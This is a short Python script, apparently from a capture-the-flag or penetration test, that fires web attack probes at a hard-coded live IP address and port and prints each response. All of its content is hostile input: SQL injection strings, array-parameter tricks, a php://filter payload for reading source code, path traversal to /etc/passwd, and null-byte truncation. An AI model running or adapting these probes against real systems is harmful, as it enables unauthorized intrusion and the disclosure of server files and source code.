# -*- coding: utf-8 -*-
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def g(path):
    try:
        r = S.get(BASE + path, timeout=20)
        return r.status_code, r.text or ""
    except Exception as e:
        return "ERR", str(e)[:80]


print("=== host web pages with params")
for p in ["/?p=1'", "/?p[]=1", "/?p=1%20and%201=1", "/search?q=%27", "/search?q=%22",
          "/?tag=php'", "/?tag[]=php", "/archive?year=2026'", "/export?type=php://filter/convert.base64-encode/resource=index.php",
          "/export?type=../../../../etc/passwd", "/export?type=json%00", "/export?type=JSON",
          "/export", "/export?type=html", "/tools/hash", "/tools/hash?x=1"]:
    st, t = g(p)
    t = " ".join(t.split())
    print("%-70s [%s] %s" % (p, st, t[:200]))
